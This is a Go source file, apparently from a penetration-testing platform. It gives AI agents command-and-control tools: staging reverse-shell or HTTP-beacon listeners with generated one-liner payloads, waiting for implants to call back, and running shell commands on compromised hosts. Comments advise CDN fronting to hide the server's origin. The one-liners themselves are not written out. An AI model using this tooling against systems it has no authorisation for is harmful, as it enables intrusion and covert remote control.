package server

import (
	"context"
	"encoding/json"
	"fmt"
	"log"
	"net"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2"
	"github.com/Autumn-27/artex/db"

	actool "github.com/Autumn-27/norma/tool"
)

// --- agent-facing C2 host tools ---
//
// The pentest workflow an agent drives: c2_stage opens a listener and returns
// the ready-to-run one-liner; c2_sessions waits for the callback; c2_exec runs
// a command on a live session and returns its output. These are host tools
// injected via hostTools() — every agent sees them, and the existing intercept
// rule layer can gate them by tool name/pattern like any other tool.
//
// Phase 1 scope: exec/shell/read-only task types only; the manager refuses
// dangerous types (kill/upload/self-delete) pending approval wiring.

// c2PortRange is the listener port window the container maps and the firewall
// opens (docker-compose 4441-4450 ↔ host 4441-4450).
var c2PortRange = [2]int{4441, 4450}

// findPublicEntry returns the running beacon listener already bound to the
// given public URL, or nil. Callbacks are stored in two shapes — a full URL
// (callback_host="https://c2.example.com") or split fields (host + scheme +
// port) — so both sides are normalized before comparing. A raw string compare
// missed the split shape, made c2_stage stack a second listener behind a
// tunnel that only routes to the first, and that listener's beacons 404'd
// forever (the tunnel forwards the hostname to one port; every other port is
// unreachable through it). Among several normalized matches the routed port
// 4443 wins, mirroring the creation heuristic below.
func (s *Server) findPublicEntry(m *c2.Manager, publicURL string) *db.C2Listener {
	want := normalizePublicCallback(publicURL)
	if want == "" {
		return nil
	}
	listeners, err := m.DB().ListC2Listeners()
	if err != nil {
		return nil
	}
	var match *db.C2Listener
	for _, l := range listeners {
		if l.Type != string(c2.ListenerTypeHTTPBeacon) && l.Type != string(c2.ListenerTypeHTTPSBeacon) {
			continue
		}
		if !m.IsListenerRunning(l.ID) {
			continue
		}
		cfg := parseListenerConfig(l)
		if cfg == nil || normalizePublicCallback(listenerPublicCallback(cfg)) != want {
			continue
		}
		if match == nil || l.BindPort == 4443 || (match.BindPort != 4443 && l.BindPort < match.BindPort) {
			match = l
		}
	}
	return match
}

// listenerPublicCallback renders a listener's effective public URL from
// either storage shape.
func listenerPublicCallback(cfg *c2.ListenerConfig) string {
	if c2.IsCallbackURL(cfg.CallbackHost) {
		return strings.TrimSpace(cfg.CallbackHost)
	}
	host := strings.TrimSpace(cfg.CallbackHost)
	if host == "" {
		return ""
	}
	scheme := strings.TrimSpace(cfg.CallbackScheme)
	if scheme != "https" {
		scheme = "http"
	}
	if cfg.CallbackPort > 0 && !((scheme == "https" && cfg.CallbackPort == 443) || (scheme == "http" && cfg.CallbackPort == 80)) {
		return fmt.Sprintf("%s://%s:%d", scheme, host, cfg.CallbackPort)
	}
	return scheme + "://" + host
}

// normalizePublicCallback canonicalizes a callback URL for comparison:
// scheme://lowercased-host with default ports (80/443) omitted.
func normalizePublicCallback(s string) string {
	s = strings.TrimRight(strings.TrimSpace(s), "/")
	if s == "" {
		return ""
	}
	if !strings.Contains(s, "://") {
		s = "http://" + s
	}
	scheme, rest, ok := strings.Cut(s, "://")
	if !ok {
		return ""
	}
	scheme = strings.ToLower(scheme)
	host, portS, hasPort := strings.Cut(rest, ":")
	host = strings.ToLower(strings.TrimSpace(host))
	if host == "" {
		return ""
	}
	if !hasPort {
		return scheme + "://" + host
	}
	if port, err := strconv.Atoi(portS); err == nil &&
		((scheme == "https" && port == 443) || (scheme == "http" && port == 80)) {
		return scheme + "://" + host
	}
	return scheme + "://" + host + ":" + portS
}

// portTaken reports whether any listener row already owns the port.
func (s *Server) portTaken(m *c2.Manager, port int) bool {
	listeners, err := m.DB().ListC2Listeners()
	if err == nil {
		for _, l := range listeners {
			if l.BindPort == port {
				return true
			}
		}
	}
	return false
}

// c2Tools returns the agent C2 tool set; nil-safe when the module is off.
func (s *Server) c2Tools() []actool.CoreTool {
	return []actool.CoreTool{
		s.toolC2Stage(),
		s.toolC2Sessions(),
		s.toolC2Exec(),
	}
}

// pickC2Port finds a free port in the mapped window: skip ports already owned
// by a listener row, then probe-bind the rest. 0 when the window is exhausted.
func (s *Server) pickC2Port(m *c2.Manager) int {
	taken := map[int]bool{}
	if listeners, err := m.DB().ListC2Listeners(); err == nil {
		for _, l := range listeners {
			taken[l.BindPort] = true
		}
	}
	for port := c2PortRange[0]; port <= c2PortRange[1]; port++ {
		if taken[port] {
			continue
		}
		ln, err := net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", port))
		if err == nil {
			_ = ln.Close()
			return port
		}
	}
	return 0
}

func (s *Server) toolC2Stage() actool.CoreTool {
	return wrTool("c2_stage",
		"Open a C2 reverse-shell listener and get the one-liner to run on the target.\n"+
			"Returns: listener_id, port, callback host, and the generated one-liner payload.\n"+
			"port is optional — a free port in the server's mapped range is picked automatically.\n"+
			"callback_host is REQUIRED when the target is not on the same machine as the ARTEX server (pass the ARTEX server's public IP or hostname the target can reach); omit it only for localhost targets.\n"+
			"kind selects the one-liner flavor: bash (default), nc, nc_mkfifo, python, perl, powershell.\n"+
			"After the target executes the payload, poll c2_sessions to see it check in, then run commands with c2_exec.",
		objSchema(map[string]any{
			"name":          strParam("optional listener name (default: auto-generated)"),
			"port":          map[string]any{"type": "integer", "description": "optional port in 4441-4450; auto-picked when empty"},
			"callback_host": strParam("host the target dials back to. For curl_http prefer the server's CDN-fronted URL (https://…) — it is the default when configured; a bare IP exposes the server. REQUIRED for remote tcp targets, omit for localhost"),
			"kind":          strParam("one-liner flavor: bash|nc|nc_mkfifo|python|perl|powershell|curl_http (default bash; curl_http opens an HTTP polling listener — best through firewalls/CDN)"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			m := s.m.C2()
			if m == nil {
				return actool.Errorf("c2 is not available on this server"), nil
			}
			var a struct {
				Name         string `json:"name"`
				Port         int    `json:"port"`
				CallbackHost string `json:"callback_host"`
				Kind         string `json:"kind"`
			}
			_ = json.Unmarshal(in, &a)
			kind := strings.ToLower(strings.TrimSpace(a.Kind))
			if kind == "" {
				kind = string(c2.OnelinerBash)
			}
			if !c2.IsValidOnelinerKind(kind) {
				return actool.Errorf("unsupported kind (use bash|nc|nc_mkfifo|python|perl|powershell|curl_http)"), nil
			}
			listenerType := string(c2.ListenerTypeTCPReverse)
			isCurl := c2.OnelinerKind(kind) == c2.OnelinerCurl
			if isCurl {
				listenerType = string(c2.ListenerTypeHTTPBeacon)
			}
			port := a.Port
			if port == 0 {
				if port = s.pickC2Port(m); port == 0 {
					return actool.Errorf(fmt.Sprintf("no free port in %d-%d", c2PortRange[0], c2PortRange[1])), nil
				}
			} else if port < c2PortRange[0] || port > c2PortRange[1] {
				return actool.Errorf(fmt.Sprintf("port must be inside %d-%d (the mapped window)", c2PortRange[0], c2PortRange[1])), nil
			}
			name := strings.TrimSpace(a.Name)
			if name == "" {
				name = fmt.Sprintf("agent-%d", time.Now().Unix())
			}
			// Callback resolution: explicit param > the server's public C2 URL
			// (CDN-fronted, hides the origin) > localhost. A URL callback only
			// applies to the curl_http channel; tcp flavors dial bare hosts.
			callback := strings.TrimSpace(a.CallbackHost)
			if isCurl && callback == "" {
				callback = c2PublicURL(s.m.pg)
			}
			// CF-fronted mode has exactly ONE public entry: the listener behind
			// the tunnel route (e.g. c2.domain → localhost:4443). Any other port
			// has no route, so a beacon dialing the domain would land on the
			// wrong listener and 404 forever. So: reuse the listener already
			// bound to this public URL; only create one when none exists
			// (preferring the routed port 4443).
			if isCurl && c2.IsCallbackURL(callback) {
				if existing := s.findPublicEntry(m, callback); existing != nil {
					oneliner, err := c2.GenerateOneliner(c2.OnelinerInput{
						Kind:         c2.OnelinerCurl,
						HTTPBaseURL:  strings.TrimRight(callback, "/"),
						ImplantToken: existing.ImplantToken,
					})
					if err != nil {
						return actool.Errorf("generate oneliner: " + err.Error()), nil
					}
					log.Printf("[c2-stage] reusing public entry %s (%s:%d) for %s", existing.ID, existing.BindHost, existing.BindPort, name)
					return jsonResult(map[string]any{
						"listener_id":   existing.ID,
						"port":          existing.BindPort,
						"callback_host": strings.TrimRight(callback, "/"),
						"kind":          kind,
						"oneliner":      oneliner,
						"hint":          "run the oneliner on the target, then poll c2_sessions (listener_id above) until it checks in",
					})
				}
				if port != 4443 { // prefer the port the tunnel routes to
					if taken := s.portTaken(m, 4443); !taken {
						port = 4443
					}
				}
			}
			created, err := m.CreateListener(c2.CreateListenerInput{
				Name:         name,
				Type:         listenerType,
				BindPort:     port,
				CallbackHost: callback,
			})
			if err != nil {
				return actool.Errorf("create listener: " + err.Error()), nil
			}
			if _, err := m.StartListener(created.ID); err != nil {
				_ = m.DeleteListener(created.ID) // never leave a dead row behind
				return actool.Errorf("start listener: " + err.Error()), nil
			}
			host := callback
			if isCurl && c2.IsCallbackURL(host) {
				// CDN-fronted: the payload dials the domain, never the server IP
			} else {
				if host == "" {
					host = "127.0.0.1"
				}
			}
			oli := c2.OnelinerInput{Kind: c2.OnelinerKind(kind), Host: host, Port: port}
			if isCurl {
				if c2.IsCallbackURL(host) {
					oli.HTTPBaseURL = strings.TrimRight(host, "/")
				} else {
					oli.HTTPBaseURL = fmt.Sprintf("http://%s:%d", host, port)
				}
				oli.ImplantToken = created.ImplantToken
			}
			oneliner, err := c2.GenerateOneliner(oli)
			if err != nil {
				return actool.Errorf("generate oneliner: " + err.Error()), nil
			}
			return jsonResult(map[string]any{
				"listener_id":   created.ID,
				"port":          port,
				"callback_host": host,
				"kind":          kind,
				"oneliner":      oneliner,
				"hint":          "run the oneliner on the target, then poll c2_sessions (listener_id above) until it checks in",
			})
		})
}

func (s *Server) toolC2Sessions() actool.CoreTool {
	return wrTool("c2_sessions",
		"List C2 sessions (implants that called back), optionally waiting for the first one.\n"+
			"listener_id narrows to one listener; wait_seconds (max 120) blocks until a session appears or the wait expires.\n"+
			"Each session: id, listener_id, hostname, username, os, arch, internal_ip, status (active/dead), first_seen, last_check_in.",
		objSchema(map[string]any{
			"listener_id":  strParam("optional: only sessions of this listener"),
			"wait_seconds": map[string]any{"type": "integer", "description": "optional: wait up to this long for the first session (max 120; default 0 = return immediately)"},
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			m := s.m.C2()
			if m == nil {
				return actool.Errorf("c2 is not available on this server"), nil
			}
			var a struct {
				ListenerID  string `json:"listener_id"`
				WaitSeconds int    `json:"wait_seconds"`
			}
			_ = json.Unmarshal(in, &a)
			if a.WaitSeconds < 0 {
				a.WaitSeconds = 0
			}
			if a.WaitSeconds > 120 {
				a.WaitSeconds = 120
			}
			filter := db.ListC2SessionsFilter{ListenerID: strings.TrimSpace(a.ListenerID)}
			deadline := time.Now().Add(time.Duration(a.WaitSeconds) * time.Second)
			var sessions []*db.C2Session
			var err error
			for {
				sessions, err = m.DB().ListC2Sessions(filter)
				if err != nil {
					return actool.Errorf("list sessions: " + err.Error()), nil
				}
				live := 0
				for _, sess := range sessions {
					if sess.Status == string(c2.SessionActive) {
						live++
					}
				}
				if live > 0 || a.WaitSeconds == 0 || time.Now().After(deadline) {
					break
				}
				select {
				case <-ctx.Done():
					return actool.Errorf("wait cancelled"), nil
				case <-time.After(2 * time.Second):
				}
			}
			out := make([]map[string]any, 0, len(sessions))
			for _, sess := range sessions {
				out = append(out, map[string]any{
					"id":            sess.ID,
					"listener_id":   sess.ListenerID,
					"hostname":      sess.Hostname,
					"username":      sess.Username,
					"os":            sess.OS,
					"arch":          sess.Arch,
					"internal_ip":   sess.InternalIP,
					"status":        sess.Status,
					"first_seen_at": sess.FirstSeenAt,
					"last_check_in": sess.LastCheckIn,
				})
			}
			return jsonResult(map[string]any{"sessions": out, "count": len(out)})
		})
}

func (s *Server) toolC2Exec() actool.CoreTool {
	return wrTool("c2_exec",
		"Run a shell command on a live C2 session and return its output.\n"+
			"Blocks until the task completes or timeout_seconds (default 90, max 300) elapses.\n"+
			"Returns: task_id, success, output (stdout+stderr), error, duration_ms.\n"+
			"Use the session id from c2_sessions. The session must be active.",
		objSchema(map[string]any{
			"session_id":      strParam("session to run the command on"),
			"command":         strParam("shell command to execute"),
			"timeout_seconds": map[string]any{"type": "integer", "description": "optional wait budget (default 90, max 300)"},
		}, "session_id", "command"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			m := s.m.C2()
			if m == nil {
				return actool.Errorf("c2 is not available on this server"), nil
			}
			var a struct {
				SessionID      string `json:"session_id"`
				Command        string `json:"command"`
				TimeoutSeconds int    `json:"timeout_seconds"`
			}
			_ = json.Unmarshal(in, &a)
			if strings.TrimSpace(a.SessionID) == "" {
				return actool.Errorf("session_id is required"), nil
			}
			if strings.TrimSpace(a.Command) == "" {
				return actool.Errorf("command is required"), nil
			}
			if a.TimeoutSeconds <= 0 {
				a.TimeoutSeconds = 90
			}
			if a.TimeoutSeconds > 300 {
				a.TimeoutSeconds = 300
			}
			task, err := m.EnqueueTask(c2.EnqueueTaskInput{
				SessionID: a.SessionID,
				TaskType:  c2.TaskTypeExec,
				Payload:   map[string]interface{}{"command": a.Command, "timeout_seconds": float64(a.TimeoutSeconds)},
				Source:    "ai",
			})
			if err != nil {
				return actool.Errorf("enqueue task: " + err.Error()), nil
			}
			deadline := time.Now().Add(time.Duration(a.TimeoutSeconds) * time.Second)
			for {
				t, err := m.DB().GetC2Task(task.ID)
				if err != nil {
					return actool.Errorf("read task: " + err.Error()), nil
				}
				if t == nil {
					return actool.Errorf("task vanished"), nil
				}
				if t.Status == string(c2.TaskSuccess) || t.Status == string(c2.TaskFailed) || t.Status == string(c2.TaskCancelled) {
					return jsonResult(map[string]any{
						"task_id":     t.ID,
						"success":     t.Status == string(c2.TaskSuccess),
						"output":      t.ResultText,
						"error":       t.Error,
						"duration_ms": t.DurationMS,
					})
				}
				if time.Now().After(deadline) {
					_ = m.CancelTask(task.ID)
					return actool.Errorf(fmt.Sprintf("task %s did not finish within %ds (queued behind another task or session stalled); retry or check c2_sessions", task.ID, a.TimeoutSeconds)), nil
				}
				select {
				case <-ctx.Done():
					_ = m.CancelTask(task.ID)
					return actool.Errorf("wait cancelled"), nil
				case <-time.After(time.Second):
				}
			}
		})
}
